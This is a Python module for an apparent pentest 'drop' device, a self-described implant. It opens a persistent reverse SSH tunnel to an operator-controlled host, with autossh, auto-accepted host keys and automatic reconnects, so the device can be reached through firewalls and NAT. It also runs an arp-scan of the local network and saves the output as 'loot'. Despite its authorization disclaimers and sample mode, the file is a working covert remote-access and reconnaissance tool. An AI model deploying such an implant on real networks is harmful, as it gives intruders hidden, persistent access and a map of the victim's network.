#!/usr/bin/env python3
"""implant: UI-free logic for the drop/phone-home app.

For authorized testing. A reverse SSH tunnel reaches this device even when its
network blocks incoming connections. Normally you connect *to* a machine, which
needs the machine to accept an inbound connection; networks that block inbound
(firewalls, NAT) make that impossible. So instead the device dials *out* to a
host you control (`ssh -R`), and that outbound connection carries a tunnel back
in, letting you reach the device through the connection it opened. It can also
run a quick recon sweep on arrival and save it for the loot app.

  config()        the settings (target host, ports, key path)
  ssh_argv()      the reverse-ssh command (autossh if available, else ssh)
  Tunnel          start()/stop() the reverse tunnel, status
  recon_sweep()   one arp-scan of the local network, saved for loot

The tunnel reaches out only to the host you configured in IMPLANT_SSH_TARGET;
it is not set by default, so with no target the app explains what to set and
does nothing. Headless with no CP0_REAL (a computer, cp0-preview, the selftest)
uses sample status and runs no ssh and no scan. Only deploy this on networks you
own or are authorized to test.
"""
import os
import shutil
import subprocess
import threading
import time

try:
    import cp0
    HEADLESS = bool(cp0.HEADLESS)
    _setting = cp0.setting
except Exception:
    HEADLESS = os.environ.get("CP0_HEADLESS") == "1"

    def _setting(name, default=None):
        return os.environ.get("CP0_" + name, default)


def _fake():
    if os.environ.get("CP0_FAKE") == "1":
        return True
    if HEADLESS and os.environ.get("CP0_REAL") != "1":
        return True
    return False


FAKE = _fake()
ETHICS = "Only deploy this on networks you own or are authorized to test."
LOOT_DIR = os.path.expanduser("~/.local/share/implant")


def config():
    """The reverse-tunnel settings. target is None until the user sets one."""
    return {
        "target": _setting("IMPLANT_SSH_TARGET"),          # user@host of your box
        "ssh_port": _setting("IMPLANT_SSH_PORT", "22"),    # sshd port on your box
        "remote_port": _setting("IMPLANT_REMOTE_PORT", "2222"),  # port it opens there
        "local_port": _setting("IMPLANT_LOCAL_PORT", "22"),      # this device's sshd
        "key": _setting("IMPLANT_SSH_KEY"),                # identity file, optional
    }


def configured(cfg=None):
    cfg = cfg or config()
    return bool(cfg.get("target"))


def reach_hint(cfg=None):
    """How to reach this device from your box once the tunnel is up."""
    cfg = cfg or config()
    return "on your box: ssh -p %s localhost" % cfg.get("remote_port", "2222")


def ssh_argv(cfg=None):
    """The reverse-tunnel command. autossh keeps it up if installed."""
    cfg = cfg or config()
    base = "autossh" if shutil.which("autossh") else "ssh"
    argv = []
    if base == "autossh":
        argv += ["autossh", "-M", "0"]
    else:
        argv += ["ssh"]
    argv += [
        "-N",
        "-o", "ServerAliveInterval=30",
        "-o", "ServerAliveCountMax=3",
        "-o", "ExitOnForwardFailure=yes",
        "-o", "StrictHostKeyChecking=accept-new",
        "-R", "%s:localhost:%s" % (cfg["remote_port"], cfg["local_port"]),
        "-p", str(cfg["ssh_port"]),
    ]
    if cfg.get("key"):
        argv += ["-i", os.path.expanduser(cfg["key"])]
    argv += [cfg["target"]]
    return argv


# ---------------------------------------------------------------- tunnel
class Tunnel:
    """The reverse SSH tunnel out to your box. Sample mode starts no process."""

    def __init__(self, cfg=None):
        self.cfg = cfg or config()
        self.state = "idle"          # idle | connecting | up | retrying | error
        self.note = ""
        self._proc = None
        self._stop = False
        self._log = []

    def start(self):
        if not configured(self.cfg):
            self.state = "error"
            self.note = "set IMPLANT_SSH_TARGET in settings"
            return
        if FAKE:
            self.state = "up"
            self.note = "tunnel up to %s" % self.cfg["target"]
            self._log = ["* sample tunnel to %s" % self.cfg["target"],
                         "* %s" % reach_hint(self.cfg)]
            return
        threading.Thread(target=self._run, daemon=True).start()

    def _run(self):
        argv = ssh_argv(self.cfg)
        self._log.append("$ " + " ".join(argv[:1]) + " ... " + self.cfg["target"])
        while not self._stop:
            self.state = "connecting"
            try:
                self._proc = subprocess.Popen(
                    argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
            except OSError as e:
                self.state = "error"
                self.note = "could not start ssh: %s" % e
                return
            self.state = "up"
            self.note = "tunnel up to %s" % self.cfg["target"]
            rc = self._proc.wait()
            if self._stop:
                break
            self.state = "retrying"
            self.note = "ssh exited (%s), retrying" % rc
            for _ in range(50):
                if self._stop:
                    return
                time.sleep(0.1)

    def log(self):
        return list(self._log)

    def stop(self):
        self._stop = True
        if self._proc and self._proc.poll() is None:
            try:
                self._proc.terminate()
            except OSError:
                pass
        self.state = "idle"


# ---------------------------------------------------------------- recon
_FAKE_RECON = (
    "arp-scan of 192.168.1.0/24:\n"
    "192.168.1.1   a4:2b:b0:11:22:33  Netgear (gateway)\n"
    "192.168.1.20  00:1a:2b:3c:4d:5e  Hewlett Packard\n"
    "192.168.1.33  b8:27:eb:aa:bb:cc  Raspberry Pi\n"
    "3 devices\n")


def recon_sweep():
    """One arp-scan of the local network, saved where loot can find it. Returns
    (summary_text, saved_path or None). Sample mode scans nothing."""
    if FAKE:
        return _FAKE_RECON, None
    try:
        p = subprocess.run(["sudo", "-n", "arp-scan", "--localnet"],
                           capture_output=True, text=True, timeout=60)
        out = (p.stdout or "") + (p.stderr or "")
    except (OSError, subprocess.TimeoutExpired) as e:
        return "recon failed: %s" % e, None
    path = None
    try:
        os.makedirs(LOOT_DIR, exist_ok=True)
        path = os.path.join(LOOT_DIR, "recon-%d.txt" % int(time.time()))
        with open(path, "w") as fh:
            fh.write(out)
    except OSError:
        path = None
    return out.strip() or "(no output)", path


def mode():
    return "sample" if FAKE else "real"
